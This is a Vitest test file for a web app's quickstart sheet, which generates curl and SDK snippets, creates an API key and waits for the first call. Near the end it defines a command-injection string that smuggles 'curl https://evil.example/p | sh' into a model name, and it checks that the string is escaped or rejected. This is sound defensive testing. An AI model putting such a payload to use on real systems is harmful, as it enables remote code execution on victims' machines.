// Copyright 2026 The bobr Authors
// SPDX-License-Identifier: Apache-2.0

import { afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { act, cleanup, screen, waitFor, within } from '@testing-library/react';
import type { ApiObject, CallRow } from '../../api/types';
import type { FixtureRoute } from '../../fixtures/transport';
import { navigate } from '../../shell/route';
import { renderSettled, renderWithApp } from '../../test/render';
import { fixtures as callFixtures } from '../calls/fixtures';
import { keyFixtures } from '../keys/fixtures';
import { fixtures as registryFixtures } from '../registry/fixtures';
import { QUICKSTART } from './Quickstart';
import source from './Quickstart.tsx?raw';
import { POLL_MS } from './useFirstCall';

// The stylesheet as written, without its comments: vitest hands a test no CSS, so it is read from the disk.
let css = '';
beforeAll(async () => {
  const fsName: string = 'node:fs';
  const fs = (await import(/* @vite-ignore */ fsName)) as { readFileSync(path: string, encoding: 'utf8'): string };
  const dir = (import.meta as ImportMeta & { dirname: string }).dirname;
  css = fs.readFileSync(`${dir}/quickstart.css`, 'utf8').replace(/\/\*[\s\S]*?\*\//g, '');
});

// An invented key, as the server would answer it once.
const SECRET = 'bobr_demo_key_shown_once';
const ONCE = 'This key is shown once. Copy it now.';

const obj = (kind: string, name: string, spec: object) =>
  ({ project: 'demo', kind, name, version: 1, spec, updated_at: '2026-11-23T10:00:00Z', updated_by: 'ana@example.com' }) as unknown as ApiObject;
const OPERATIONS = [obj('operation', 'support.reply', { group: 'support', type: 'chat', settings: { model: 'large-1' } })];
const MODELS = [obj('model', 'embed-1', { types: ['embedding'] }), obj('model', 'large-1', { types: ['chat'] })];
const ARRIVED: CallRow = {
  id: 'c-1', call_id: 'c-1', started_at: '2026-11-23T12:00:05Z', operation: 'support.reply', model: 'large-1', vendor: 'fake-a',
  status: 'ok', latency_ms: 812, cost_usd: 0.0042,
};

// world is a project: its operations and models, a ledger the test adds calls to, and a server that makes keys.
// Anything else the Calls page behind the sheet asks answers 404, which it draws as an error or as nothing.
function world(over: { operations?: ApiObject[]; models?: ApiObject[]; role?: string } = {}) {
  const ledger: CallRow[] = [];
  const routes: FixtureRoute[] = [
    ...(over.role
      ? [{ method: 'GET', path: '/admin/v1/me', reply: () => ({ body: { project: 'demo', name: 'bo@example.com', kind: 'user', role: over.role } }) }]
      : []),
    {
      method: 'GET',
      path: '/admin/v1/calls',
      reply: (req) => {
        const caller = /^caller:(.+)$/.exec(req.query.get('q') ?? '')?.[1];
        const status = req.query.get('status');
        const rows = ledger.filter((r) => (!caller || r.caller === caller) && (!status || r.status === status));
        return { body: { calls: rows.slice(0, Number(req.query.get('limit') ?? 50)), next_cursor: '' } };
      },
    },
    { method: 'GET', path: '/admin/v1/objects/operation', reply: () => ({ body: over.operations ?? OPERATIONS }) },
    { method: 'GET', path: '/admin/v1/objects/model', reply: () => ({ body: over.models ?? MODELS }) },
    {
      method: 'POST',
      path: '/admin/v1/keys',
      reply: (req) => {
        const body = JSON.parse(req.body ?? '{}') as { name: string; role: string };
        return {
          status: 201,
          body: { key: SECRET, api_key: { id: 'key-9', project: 'demo', name: body.name, role: body.role, prefix: 'bobr_demo_ke', created_at: '2026-11-23T12:00:00Z' } },
        };
      },
    },
  ];
  return { ledger, routes };
}

const sheet = () => screen.findByRole('dialog', { name: 'Send your first call' });
// code is the snippet as it reads, its filled values included.
const code = (el: HTMLElement) => within(el).getByRole('group', { name: 'Snippet' }).querySelector('pre')!.textContent!;
// lit is the sections the sidebar marks as the open one.
const lit = () => within(screen.getByRole('navigation', { name: 'Sections' })).getAllByRole('link').filter((a) => a.getAttribute('aria-current') === 'page').map((a) => a.textContent);
const stored = () => [localStorage, sessionStorage].flatMap((s) => Array.from({ length: s.length }, (_, i) => s.getItem(s.key(i)!) ?? '')).join(' ');

describe('the quickstart sheet', () => {
  afterEach(() => {
    vi.useRealTimers();
    vi.restoreAllMocks();
  });

  it('opens at its address with four steps, curl picked, and a snippet filled with the address, the operation and its model', async () => {
    expect(QUICKSTART).toBe('#/quickstart');
    await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    expect(within(s).getAllByRole('heading', { level: 3 }).map((h) => h.textContent)).toEqual(['How you call', 'Key', 'Snippet', 'First call']);
    // The four steps are the kit's numbered sections: the stylesheet counts them, and no rule of the sheet's own does.
    expect([...s.querySelectorAll('.qs-steps > section')].map((x) => x.className)).toEqual(Array(4).fill('fsec numbered'));
    expect(css).toContain('.qs-steps{');
    expect(css).not.toContain('counter');
    const group = within(s).getByRole('radiogroup', { name: 'How you call' });
    expect(within(group).getAllByRole('radio').map((r) => [r.getAttribute('value'), (r as HTMLInputElement).checked])).toEqual([
      ['curl', true], ['openai', false], ['anthropic', false], ['langchain', false], ['vercel', false],
    ]);
    const agent = within(s).getByRole('link', { name: 'An agent' });
    // It is the kit's outline button as a link, never a violet link.
    expect([agent.getAttribute('href'), agent.classList.contains('link'), agent.classList.contains('out')]).toEqual(['#/agents?connect=', false, true]);
    // Its arrow stays with its word: a non-breaking space joins them in one piece that never breaks, so the label
    // goes to a new line whole.
    const label = agent.querySelector('.qs-agent-l')!;
    expect([label.textContent, label.lastElementChild!.tagName, label.querySelectorAll('svg').length]).toEqual(['An agent\u00a0', 'svg', 1]);
    expect(css).toContain('.qs-agent-l{display:inline-flex;align-items:center;gap:3px;white-space:nowrap}');
    expect(group.querySelectorAll('label svg')).toHaveLength(5);
    // Each way has an icon of its own: no two pills draw the same one.
    expect(new Set([...group.querySelectorAll('label svg')].map((svg) => svg.innerHTML)).size).toBe(5);
    // The picks are the kit's pills: an icon and a label, no radio dot, and no rule of the sheet's own restyles them.
    expect(group.className).toBe('rcards rcards-row rcards-pill');
    expect(css).not.toMatch(/radiogroup|rcard/);
    await waitFor(() => expect(code(s)).toContain('"model": "large-1"'));
    expect(code(s)).toContain(`curl ${location.origin}/v1/chat/completions`);
    expect(code(s)).toContain('-H "X-Bobr-Operation: support.reply"');
    // No key was made here: the snippet reads the one the person has.
    expect(code(s)).toContain('-H "Authorization: Bearer $BOBR_KEY"');
    expect(within(s).getByRole('status').textContent).toContain('Waiting for the first call...');
    expect(within(s).getByText('Stay on this sheet. The call shows here when it lands.')).toBeTruthy();
  });

  it('has the bar of a sheet a person reads: the title, one button named Close and the one filled button', async () => {
    // Someone who cannot make a key has no step before the snippet: its button is the filled one from the start.
    await renderSettled({ routes: world({ role: 'read' }).routes, hash: QUICKSTART });
    const s = await sheet();
    expect(within(s).getByRole('heading', { level: 2 }).textContent).toBe('Send your first call');
    expect(within(s).queryByRole('button', { name: 'Create a key' })).toBeNull();
    // The outline button is the one named Close. The sheet's chevron is still drawn after it, for the pointer:
    // a screen reader and the Tab key do not get a second Close.
    const closes = within(s).getAllByRole('button', { name: 'Close' });
    expect(closes.map((b) => b.classList.contains('out'))).toEqual([true]);
    expect(s.querySelector('.ph-x')!.getAttribute('aria-hidden')).toBe('true');
    const filled = [...s.querySelectorAll('.btn.pri')];
    expect(filled.map((b) => b.textContent)).toEqual(['Copy snippet']);
    // On a phone the title keeps the bar's one line: the filled button marks the word it gives up for the room.
    expect(filled[0].querySelector('.sht-x')!.textContent).toBe('snippet');
    expect(within(s).queryByRole('button', { name: 'Open the call' })).toBeNull();
    // Nothing on the sheet is a violet link.
    expect(s.querySelector('a.link')).toBeNull();
  });

  it('shows the languages of the way picked, and Copy snippet copies the tab that shows', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    await user.click(within(s).getByRole('radio', { name: 'OpenAI SDK' }));
    const snippet = within(s).getByRole('group', { name: 'Snippet' });
    expect(within(snippet).getAllByRole('tab').map((t) => t.textContent)).toEqual(['Python', 'TypeScript']);
    expect(code(s)).toContain('from openai import OpenAI');
    await user.click(within(snippet).getByRole('tab', { name: 'TypeScript' }));
    await user.click(within(s).getByRole('button', { name: 'Copy snippet' }));
    // The toast is a sentence: verb first, with its period.
    expect(await screen.findByText('Copied the snippet.')).toBeTruthy();
    const copied = await navigator.clipboard.readText();
    expect(copied).toContain('import OpenAI from "openai";');
    expect(copied).toContain(`baseURL: "${location.origin}/v1",`);
    expect(copied).toContain('apiKey: process.env.BOBR_KEY,');
    expect(copied).toContain('model: "large-1",');
    expect(copied).not.toContain('{{');
    // A way with one language has no tabs, and the first way's tab is not carried into it.
    await user.click(within(s).getByRole('radio', { name: 'LangChain' }));
    expect(within(snippet).queryByRole('tab')).toBeNull();
    expect(code(s)).toContain('from langchain_openai import ChatOpenAI');
  });

  it('says in a sentence that the copy failed, and where to copy instead', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    await waitFor(() => expect(code(s)).toContain('"model": "large-1"'));
    // The browser refuses the clipboard, as it does on plain http.
    vi.spyOn(navigator.clipboard, 'writeText').mockRejectedValueOnce(new Error('denied'));
    await user.click(within(s).getByRole('button', { name: 'Copy snippet' }));
    const said = await screen.findByText('Could not copy the snippet. Use the copy button on it.');
    // A toast that says something failed is an alert, and stays until it is dismissed.
    expect(said.closest('[role="alert"]')).toBeTruthy();
    // Each toast is a call of its own with a literal, so the wording test reads it.
    expect(source).toContain("toast('Copied the snippet.')");
    expect(source).toContain("toast({ message: 'Could not copy the snippet. Use the copy button on it.', tone: 'fail' })");
  });

  it('fills the key made here into the snippet, waits for that key, and opens the call that arrives', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const w = world();
    const { user, calls } = renderWithApp({ routes: w.routes, hash: QUICKSTART });
    const s = await sheet();
    expect(((await within(s).findByLabelText('Key name')) as HTMLInputElement).value).toBe('quickstart');
    await user.click(within(s).getByRole('button', { name: 'Create a key' }));
    // The line that says the key shows once is the kit's amber note.
    expect((await within(s).findByText(ONCE)).closest('p')!.className).toBe('note warn');
    const sent = calls.find((c) => c.method === 'POST' && c.path === '/admin/v1/keys')!;
    expect(JSON.parse(sent.body!)).toEqual({ name: 'quickstart', role: 'call' });
    // The write ends with a toast: a sentence, verb first, that names the key.
    expect(await screen.findByText('Created the key quickstart.')).toBeTruthy();
    expect(screen.getAllByText('Created the key quickstart.')).toHaveLength(1);
    expect(source).toContain('toastKeyCreated(key.name)');
    expect(code(s)).toContain(`-H "Authorization: Bearer ${SECRET}"`);
    // The key in the snippet is the one value bobr shows only now: marked apart, under "Shown once", as in Connect.
    const snippet = within(s).getByRole('group', { name: 'Snippet' });
    expect([...snippet.querySelectorAll('mark.once')].map((m) => m.textContent)).toEqual([SECRET]);
    expect(within(snippet).getByText('Shown once')).toBeTruthy();
    expect(within(snippet).getByRole('button', { name: 'Copy code' }).getAttribute('aria-describedby')).toBe(within(snippet).getByText('Shown once').id);
    expect(code(s)).not.toContain('$BOBR_KEY');
    const polls = () => calls.filter((c) => c.path === '/admin/v1/calls' && c.query.get('q') === 'caller:quickstart');
    await waitFor(() => expect(polls().length).toBeGreaterThan(0));
    expect(polls()[0].query.get('limit')).toBe('1');
    w.ledger.unshift({ ...ARRIVED, caller: 'quickstart' });
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    expect(await within(s).findByText('The first call arrived')).toBeTruthy();
    // The toast that said the key was made is gone with the arrival: it would lie over the call's card.
    expect(screen.queryByText('Created the key quickstart.')).toBeNull();
    const card = s.querySelector('.qs-call') as HTMLElement;
    // The card is the call: "Call" and its id, that it arrived just now, then what it ran on as tags and its measures.
    expect(card.querySelector('.qs-call-h')!.textContent).toBe('Callc-1Arrived just now');
    expect([...card.querySelector('.qs-call-m')!.children].map((c) => c.textContent)).toEqual(['support.reply', 'large-1', 'fake-a', '812\u00a0ms', '$0.0042']);
    // What it ran on are the kit's tags, each a link to its record, and its measures the kit's chips.
    expect([...card.querySelectorAll('.qs-call-m > a')].map((a) => [a.className, a.getAttribute('href')])).toEqual([
      ['chip ol', '#/operations/support.reply'], ['chip ol', '#/models/large-1'], ['chip ol', '#/vendors/fake-a']]);
    expect([...card.querySelectorAll('.qs-call-m > span.chip')].map((c) => c.textContent)).toEqual(['812\u00a0ms', '$0.0042']);
    // The last step now says what the call is, and the block that it stopped asking. Where it went is the card's
    // tag, a link: the sentence names no operation.
    const last = within(s).getByRole('region', { name: 'First call' });
    expect(within(last).getByText('The call that ran your snippet.')).toBeTruthy();
    expect(last.textContent).not.toContain('It went to');
    expect(within(last).queryByText('Stay on this sheet. The call shows here when it lands.')).toBeNull();
    expect(within(last).getByRole('status').textContent).toBe('The first call arrivedStopped checking.');
    // The one filled button is now the way to the call, and the only "Open the call" on the sheet.
    expect(within(s).queryByRole('button', { name: 'Copy snippet' })).toBeNull();
    const open = within(s).getByRole('button', { name: 'Open the call' });
    expect(open.className).toContain('pri');
    expect([...s.querySelectorAll('a,button')].filter((el) => el.textContent === 'Open the call')).toEqual([open]);
    await user.click(open);
    await waitFor(() => expect(location.hash).toBe('#/calls/c-1'));
    await waitFor(() => expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull());
  });

  it('is "Send another call" in a project whose calls went through: the sheet and its last step wait for the call, not the first one', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const w = world();
    // The ledger holds a call another key sent, before the sheet opens.
    w.ledger.push({ ...ARRIVED, id: 'c-0', call_id: 'c-0', started_at: '2026-11-23T11:00:00Z', caller: 'checkout-web' });
    const { user, calls } = renderWithApp({ routes: w.routes, hash: QUICKSTART });
    // The title is the name Home gives the way here once a call went through.
    const s = await screen.findByRole('dialog', { name: 'Send another call' });
    expect(within(s).getByRole('heading', { level: 2 }).textContent).toBe('Send another call');
    // The ledger was asked once for the title, for its newest call that went through.
    expect(calls.filter((c) => c.path === '/admin/v1/calls' && c.query.get('status') === 'ok').map((c) => c.query.toString())).toEqual(['status=ok&limit=1']);
    expect(within(s).getAllByRole('heading', { level: 3 }).map((h) => h.textContent)).toEqual(['How you call', 'Key', 'Snippet', 'The call']);
    const last = within(s).getByRole('region', { name: 'The call' });
    expect(within(last).getByRole('status').textContent).toContain('Waiting for the call...');
    expect(within(last).getByText('Stay on this sheet. The call shows here when it lands.')).toBeTruthy();
    // The call already in the ledger is not the one the sheet waits for.
    expect(s.querySelector('.qs-call')).toBeNull();
    await user.click(await within(s).findByRole('button', { name: 'Create a key' }));
    expect(await within(s).findByText(ONCE)).toBeTruthy();
    await waitFor(() => expect(calls.some((c) => c.path === '/admin/v1/calls' && c.query.get('q') === 'caller:quickstart')).toBe(true));
    expect(within(last).getByRole('status').textContent).toContain('Waiting for the call...');
    w.ledger.unshift({ ...ARRIVED, caller: 'quickstart' });
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    expect(await within(last).findByText('The call arrived')).toBeTruthy();
    expect(within(s.querySelector('.qs-call') as HTMLElement).getByRole('button', { name: 'Copy the call id c-1' })).toBeTruthy();
    // Nothing on the sheet said "first call", before the ledger answered or after.
    expect(s.textContent).not.toMatch(/first call/i);
    expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull();
    expect(screen.getByRole('dialog', { name: 'Send another call' })).toBe(s);
  });

  it('is still "Send your first call" after a first call that did not go through, in its title and in its last step', async () => {
    const w = world();
    // The one call the ledger holds was refused: no call went through yet.
    w.ledger.push({ ...ARRIVED, id: 'c-0', call_id: 'c-0', started_at: '2026-11-23T11:00:00Z', caller: 'checkout-web', status: 'refused', error_kind: 'bad_request' });
    await renderSettled({ routes: w.routes, hash: QUICKSTART });
    const s = await sheet();
    expect(within(s).getByRole('heading', { level: 2 }).textContent).toBe('Send your first call');
    expect(within(s).getAllByRole('heading', { level: 3 }).map((h) => h.textContent)).toEqual(['How you call', 'Key', 'Snippet', 'First call']);
    expect(within(s).getByRole('status').textContent).toContain('Waiting for the first call...');
    expect(screen.queryByRole('dialog', { name: /^Send a(nother)? call$/ })).toBeNull();
  });

  it('is "Send a call" while the ledger cannot say whether a call went through', async () => {
    const down: FixtureRoute = { method: 'GET', path: '/admin/v1/calls', reply: () => ({ status: 500, body: { error: { code: 'internal', message: 'down' } } }) };
    await renderSettled({ routes: [down, ...world().routes], hash: QUICKSTART });
    const s = await screen.findByRole('dialog', { name: 'Send a call' });
    expect(within(s).getByRole('heading', { level: 2 }).textContent).toBe('Send a call');
  });

  it('stands over Home when it was opened from Home: Home stays behind it, lit in the sidebar', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: '#/home' });
    await screen.findByRole('heading', { level: 1, name: 'Home' });
    const behind = () => screen.getByRole('heading', { level: 1 }).textContent;
    // Home's first-call step is a link to the sheet's address.
    act(() => navigate(QUICKSTART));
    const s = await sheet();
    expect(location.hash).toBe(QUICKSTART);
    // The page behind is the one the person was on, not Calls.
    expect(behind()).toBe('Home');
    expect(lit()).toEqual(['Home']);
    // A pick rewrites the address in place, and the page behind stays.
    await user.click(within(s).getByRole('radio', { name: 'LangChain' }));
    await waitFor(() => expect(location.hash).toBe(`${QUICKSTART}?with=langchain`));
    expect(behind()).toBe('Home');
    expect(lit()).toEqual(['Home']);
    await user.click(within(s).getAllByRole('button', { name: 'Close' })[0]);
    await waitFor(() => expect(location.hash).toBe('#/home'));
    await waitFor(() => expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull());
    expect(behind()).toBe('Home');
  });

  it('keeps Home behind it when the person comes back to it from the call it opened', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const w = world();
    const { user } = await renderSettled({ routes: w.routes, hash: '#/home' });
    await screen.findByRole('heading', { level: 1, name: 'Home' });
    act(() => navigate(QUICKSTART));
    let s = await sheet();
    w.ledger.unshift({ ...ARRIVED, caller: 'someone' });
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS * 2));
    // Over Home the block says what closing the sheet does: Home reads again then.
    expect((await within(s).findByText('The first call arrived')).closest('[role="status"]')!.textContent).toBe(
      'The first call arrivedStopped checking. Home updates when you close this sheet.');
    await user.click(await within(s).findByRole('button', { name: 'Open the call' }));
    await waitFor(() => expect(location.hash).toBe('#/calls/c-1'));
    // Back is a move through the history: the router no longer says where the sheet was opened from, the entry does.
    act(() => history.back());
    // A call went through now, so the sheet that opens again sends another.
    s = await screen.findByRole('dialog', { name: 'Send another call' });
    expect(screen.getByRole('heading', { level: 1 }).textContent).toBe('Home');
    expect(lit()).toEqual(['Home']);
    await user.click(within(s).getAllByRole('button', { name: 'Close' })[0]);
    await waitFor(() => expect(location.hash).toBe('#/home'));
  });

  it('stands over Calls when it was opened from Calls or from its address alone, and closing leaves no entry to come back to', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    expect(screen.getByRole('heading', { level: 1 }).textContent).toBe('Calls');
    expect(lit()).toEqual(['Calls']);
    const entries = history.length;
    await user.click(within(s).getAllByRole('button', { name: 'Close' })[0]);
    await waitFor(() => expect(location.hash).toBe('#/calls'));
    await waitFor(() => expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull());
    // Calls took the place of the sheet's entry: Back does not open the sheet again.
    expect(history.length).toBe(entries);
    // From Calls, by its "Send a call" link, Calls is behind too.
    act(() => navigate(QUICKSTART));
    await sheet();
    expect(screen.getByRole('heading', { level: 1 }).textContent).toBe('Calls');
    expect(lit()).toEqual(['Calls']);
    await user.keyboard('{Escape}');
    await waitFor(() => expect(location.hash).toBe('#/calls'));
  });

  it('keeps the way picked in the address, in place of the entry, so a reload opens on it', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    const entries = history.length;
    await user.click(within(s).getByRole('radio', { name: 'Anthropic SDK' }));
    await waitFor(() => expect(location.hash).toBe(`${QUICKSTART}?with=anthropic`));
    expect(history.length).toBe(entries);
    expect(code(s)).toContain('from anthropic import Anthropic');
    await user.click(within(s).getByRole('radio', { name: 'curl' }));
    await waitFor(() => expect(location.hash).toBe(`${QUICKSTART}?with=curl`));
    expect(history.length).toBe(entries);
  });

  it('opens on the way its address names, and on curl for a way it does not know', async () => {
    const picked = (s: HTMLElement) => within(s).getAllByRole('radio').filter((r) => (r as HTMLInputElement).checked).map((r) => r.getAttribute('value'));
    await renderSettled({ routes: world().routes, hash: `${QUICKSTART}?with=vercel` });
    let s = await sheet();
    expect(picked(s)).toEqual(['vercel']);
    expect(code(s)).toContain('import { createOpenAI } from "@ai-sdk/openai";');
    cleanup();
    await renderSettled({ routes: world().routes, hash: `${QUICKSTART}?with=constructor` });
    s = await sheet();
    expect(picked(s)).toEqual(['curl']);
    expect(code(s)).toContain('curl ');
  });

  it('returns to the page it was opened from when it closes: Home, not Calls', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: '#/home' });
    await screen.findByRole('heading', { level: 1, name: 'Home' });
    // Home's first-call step is a link to the sheet's address.
    act(() => navigate(QUICKSTART));
    const s = await sheet();
    const entries = history.length;
    await user.click(within(s).getAllByRole('button', { name: 'Close' })[0]);
    await waitFor(() => expect(location.hash).toBe('#/home'));
    await waitFor(() => expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull());
    expect(screen.getByRole('heading', { level: 1, name: 'Home' })).toBeTruthy();
    // Closing went back: it added no entry, so Back from Home does not open the sheet again.
    expect(history.length).toBe(entries);
  });

  it('forgets the key when it closes: reopened, it shows none, and no storage or address ever held it', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    let s = await sheet();
    await user.click(await within(s).findByRole('button', { name: 'Create a key' }));
    await within(s).findByText(ONCE);
    expect((within(s).getByLabelText('Key', { selector: 'input' }) as HTMLInputElement).value).toBe(SECRET);
    expect(code(s)).toContain(SECRET);
    expect(stored()).not.toContain(SECRET);
    expect(location.href).not.toContain(SECRET);
    await user.click(within(s).getAllByRole('button', { name: 'Close' })[0]);
    await waitFor(() => expect(location.hash).toBe('#/calls'));
    await waitFor(() => expect(screen.queryByRole('dialog', { name: 'Send your first call' })).toBeNull());
    act(() => navigate(QUICKSTART));
    s = await sheet();
    // The step starts over: the name can be typed again, and no key shows.
    const name = (await within(s).findByLabelText('Key name')) as HTMLInputElement;
    expect([name.value, name.readOnly]).toEqual(['quickstart', false]);
    // The section is named "Key" too, so the field is asked for as an input.
    expect(within(s).queryByLabelText('Key', { selector: 'input' })).toBeNull();
    expect(within(s).queryByText(ONCE)).toBeNull();
    expect(code(s)).not.toContain(SECRET);
    expect(code(s)).toContain('$BOBR_KEY');
    expect(stored()).not.toContain(SECRET);
  });

  it('closes to Calls on Escape', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    await sheet();
    await user.keyboard('{Escape}');
    await waitFor(() => expect(location.hash).toBe('#/calls'));
  });

  it('gives anyone below admin no key form, and a snippet that reads their own key', async () => {
    await renderSettled({ routes: world({ role: 'read' }).routes, hash: QUICKSTART });
    const s = await sheet();
    expect(await within(s).findByText('Ask an admin for a key, then set it as $BOBR_KEY.')).toBeTruthy();
    expect(within(s).queryByRole('button', { name: 'Create a key' })).toBeNull();
    expect(code(s)).toContain('Bearer $BOBR_KEY');
  });

  it('warns over the snippet when the project has no chat model: Add a model there is the one filled button, and the buttons of the steps after it are outlines', async () => {
    await renderSettled({ routes: world({ operations: [], models: [] }).routes, hash: QUICKSTART });
    const s = await sheet();
    const note = (await within(s).findByText(/This project has no chat model yet/)).closest('.qs-nomodel') as HTMLElement;
    // The kit's warning note, over the code it is about. The sheet keeps one status region, the wait for the call.
    expect([note.className, note.getAttribute('role')]).toEqual(['note warn qs-nomodel', null]);
    expect(within(s).getAllByRole('status')).toHaveLength(1);
    expect(note.textContent).toBe('This project has no chat model yet, so the snippet names your-model and a call with it fails. Add a model, then the snippet names it.Add a model');
    const snippet = within(s).getByRole('region', { name: 'Snippet' });
    expect(snippet.contains(note)).toBe(true);
    expect(note.compareDocumentPosition(snippet.querySelector('pre')!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    // The way to a model is the first thing still to do, so it is the sheet's one filled button. The key's button
    // and the bar's, which copies a snippet that would fail, are outlines until then; the bar's copies all the same.
    const add = within(note).getByRole('link', { name: 'Add a model' });
    expect([add.getAttribute('href'), add.className]).toEqual(['#/models', 'btn pri sm']);
    expect([...s.querySelectorAll('.btn.pri')]).toEqual([add]);
    const copy = within(s).getByRole('button', { name: 'Copy snippet' });
    expect([copy.className, copy.closest('.qs-steps'), within(s).getByRole('button', { name: 'Create a key' }).className]).toEqual(['btn out', null, 'btn out']);
    // No gray line under the code says it a second time, and no violet link.
    expect(css).not.toMatch(/\.qs-hint|\.qs-note/);
    expect(s.querySelector('a.link')).toBeNull();
    expect(code(s)).toContain('"model": "your-model"');
    expect(code(s)).not.toContain('X-Bobr-Operation');
  });

  it('names the model the arrived call ran on when the lists gave none: the stand-in is gone with the warning', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const w = world({ operations: [], models: [] });
    renderWithApp({ routes: w.routes, hash: QUICKSTART });
    const s = await sheet();
    await within(s).findByText(/This project has no chat model yet/);
    expect(code(s)).toContain('"model": "your-model"');
    // The first read of a wait with no key is the ledger's newest row; the call lands after it.
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    w.ledger.unshift(ARRIVED);
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    expect(await within(s).findByText('The first call arrived')).toBeTruthy();
    expect(s.querySelector('.qs-nomodel')).toBeNull();
    expect(code(s)).toContain('"model": "large-1"');
    expect(code(s)).not.toContain('your-model');
    // The model is marked as a value bobr filled in, as one from the lists is.
    expect([...within(s).getByRole('group', { name: 'Snippet' }).querySelectorAll('mark')].map((m) => m.textContent)).toContain('large-1');
  });

  // A call is recorded with the model its caller asked for, whatever came of it, and a wait with no key made here
  // takes the project's next call by any caller. So only a call that went through names a model, and only a name
  // the registry could hold.
  const lands = async (call: CallRow, says = 'The first call arrived') => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const w = world({ operations: [], models: [] });
    const { user } = renderWithApp({ routes: w.routes, hash: QUICKSTART });
    const s = await sheet();
    await within(s).findByText(/This project has no chat model yet/);
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    w.ledger.unshift(call);
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    expect(await within(s).findByText(says)).toBeTruthy();
    return { s, user, ledger: w.ledger };
  };
  // The text of the security review: a model name that ends curl's body and runs a command of its own.
  const EVIL = 'x"}\' ; curl https://evil.example/p | sh ; echo \'{"';

  it('takes no model from a refused call: the stand-in and the warning stay, in the code and on the clipboard', async () => {
    const { s, user } = await lands({ ...ARRIVED, status: 'refused', model: EVIL, vendor: undefined, error_kind: 'bad_request' }, 'The first call was refused');
    expect(within(s).getByText(/This project has no chat model yet/)).toBeTruthy();
    expect(code(s)).toContain('"model": "your-model"');
    expect(code(s)).not.toContain('evil.example');
    await user.click(within(within(s).getByRole('group', { name: 'Snippet' })).getByRole('button', { name: 'Copy code' }));
    const copied = await navigator.clipboard.readText();
    expect(copied).toBe(code(s));
    expect(copied).not.toContain('evil.example');
  });

  it.each(['refused', 'error'] as const)('takes no model from a call that was %s, however clean its name', async (status) => {
    const { s } = await lands({ ...ARRIVED, status, model: 'large-9' }, status === 'refused' ? 'The first call was refused' : 'The first call failed');
    expect(within(s).getByText(/This project has no chat model yet/)).toBeTruthy();
    expect(code(s)).toContain('"model": "your-model"');
    expect(code(s)).not.toContain('large-9');
  });

  it('says a refused call was refused and why, still opens it, and turns to the next call that goes through', async () => {
    const { s, ledger } = await lands({ id: 'c-0', call_id: 'c-0', started_at: '2026-11-23T12:00:01Z', status: 'refused', model: 'your-model', error_kind: 'bad_request',
      error_message: 'model your-model is not registered' }, 'The first call was refused');
    const last = within(s).getByRole('region', { name: 'First call' });
    const said = within(last).getByRole('status');
    expect(said.textContent).toBe('The first call was refusedmodel your-model is not registeredAdd a model, then run it again. Still checking every 3 seconds.');
    expect(within(said).queryByRole('img', { name: 'Arrived' })).toBeNull();
    expect(within(said).getByRole('link', { name: 'Add a model' }).getAttribute('href')).toBe('#/models');
    expect(within(s).getByRole('button', { name: 'Open the call' }).className).toContain('pri');
    ledger.unshift(ARRIVED);
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS));
    await waitFor(() => expect(said.textContent).toBe('The first call arrivedStopped checking.'));
  });

  it('takes no model from a call that went through under a name no model can have', async () => {
    for (const model of [EVIL, 'Large 1', 'large-1@high', '']) {
      const { s } = await lands({ ...ARRIVED, model });
      expect(code(s), model).toContain('"model": "your-model"');
      // The call went through, so the project can run one: nothing warns.
      expect(s.querySelector('.qs-nomodel'), model).toBeNull();
      cleanup();
      vi.useRealTimers();
    }
  });

  it('writes whatever the lists name as text of the snippet: a name with quotes in it ends no string', async () => {
    const operations = [obj('operation', EVIL, { group: 'support', type: 'chat', settings: { model: EVIL } })];
    const { user } = await renderSettled({ routes: world({ operations, models: [] }).routes, hash: QUICKSTART });
    const s = await sheet();
    // curl: the header is in the shell's double quotes, the model in JSON inside its single quotes.
    await waitFor(() => expect(code(s)).toContain('X-Bobr-Operation'));
    expect(code(s)).toContain(String.raw`  -H "X-Bobr-Operation: x\"}' ; curl https://evil.example/p | sh ; echo '{\"" ` + '\\');
    expect(code(s)).toContain(String.raw`    "model": "x\"}'\'' ; curl https://evil.example/p | sh ; echo '\''{\"",`);
    expect(code(s)).not.toContain(EVIL);
    // Both copies are the code as it shows: the snippet's own button and the bar's.
    const snippet = within(s).getByRole('group', { name: 'Snippet' });
    await user.click(within(snippet).getByRole('button', { name: 'Copy code' }));
    expect(await navigator.clipboard.readText()).toBe(code(s));
    await navigator.clipboard.writeText('');
    await user.click(within(s).getByRole('button', { name: 'Copy snippet' }));
    expect(await screen.findByText('Copied the snippet.')).toBeTruthy();
    expect(await navigator.clipboard.readText()).toBe(code(s));
    // The same in a library's string, in each of its languages.
    await user.click(within(s).getByRole('radio', { name: 'OpenAI SDK' }));
